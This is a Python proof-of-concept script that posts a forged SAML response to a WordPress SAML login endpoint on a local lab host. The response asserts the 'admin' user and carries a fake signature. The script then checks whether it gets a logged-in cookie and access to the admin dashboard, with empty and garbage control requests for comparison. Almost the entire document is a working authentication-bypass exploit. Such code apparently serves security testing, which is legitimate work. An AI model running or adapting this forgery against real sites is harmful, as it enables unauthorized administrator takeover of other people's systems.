import base64, http.cookiejar, re, sys, urllib.parse, urllib.request, urllib.error
B = "http://127.0.0.1:8095"
ACS = "/wp-login.php?option=saml_user_login"
XML = '''<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_r1" Version="2.0" IssueInstant="2026-12-10T00:00:00Z" Destination="http://127.0.0.1:8095/wp-login.php?option=saml_user_login"><saml:Issuer>http://lab-idp.local/metadata</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status><saml:Assertion ID="_a1" Version="2.0" IssueInstant="2026-12-10T00:00:00Z"><saml:Issuer>http://lab-idp.local/metadata</saml:Issuer><saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="2030-12-10T00:00:00Z" Recipient="http://127.0.0.1:8095/wp-login.php?option=saml_user_login"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="2020-01-01T00:00:00Z" NotOnOrAfter="2030-12-10T00:00:00Z"><saml:AudienceRestriction><saml:Audience>http://127.0.0.1:8095</saml:Audience></saml:AudienceRestriction></saml:Conditions><saml:AuthnStatement AuthnInstant="2026-12-10T00:00:00Z"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement><ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#"><ds:SignedInfo><ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/><ds:SignatureMethod Algorithm="http://www.w3.org/2000/09/xmldsig#rsa-sha1"/><ds:Reference URI="#_a1"><ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms><ds:DigestMethod Algorithm="http://www.w3.org/2000/09/xmldsig#sha1"/><ds:DigestValue>AAAAAAAAAAAAAAAAAAAAAAAAAAA=</ds:DigestValue></ds:Reference></ds:SignedInfo><ds:SignatureValue>bm90LWEtcmVhbC1zaWduYXR1cmU=</ds:SignatureValue><ds:KeyInfo><ds:X509Data><ds:X509Certificate>AAAA</ds:X509Certificate></ds:X509Data></ds:KeyInfo></ds:Signature></saml:Assertion></samlp:Response>'''

class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k): return None

def attempt(b64, label):
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), NoRedirect)
    op.addheaders = [("User-Agent", "Mozilla/5.0")]
    data = urllib.parse.urlencode({"SAMLResponse": b64}).encode()
    try:
        r = op.open(B + ACS, data=data, timeout=25)
        st, loc, body = r.status, r.headers.get("Location"), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        st, loc, body = e.code, e.headers.get("Location"), e.read().decode("utf-8", "replace")
    names = [c.name for c in cj]
    li = [n for n in names if n.startswith("wordpress_logged_in")]
    dash = 0
    if li:
        ck = "; ".join(f"{c.name}={c.value}" for c in cj)
        try:
            rr = op.open(urllib.request.Request(B + "/wp-admin/index.php",
                        headers={"Cookie": ck, "User-Agent": "Mozilla/5.0"}), timeout=25)
            dash = rr.status
            body2 = rr.read().decode("utf-8", "replace")
            dash = dash if "Dashboard" in body2 else -rr.status
        except urllib.error.HTTPError as e:
            dash = -e.code
    title = re.findall(r"<title>([^<]+)</title>", body)
    print(f"{label}: http={st} loc={loc} cookie={bool(li)} admin={dash} title={title[:1]}")

attempt(base64.b64encode(XML.encode()).decode(), "forged-sig")
attempt("", "control-empty")
attempt(base64.b64encode(b"<x/>").decode(), "control-garbage")
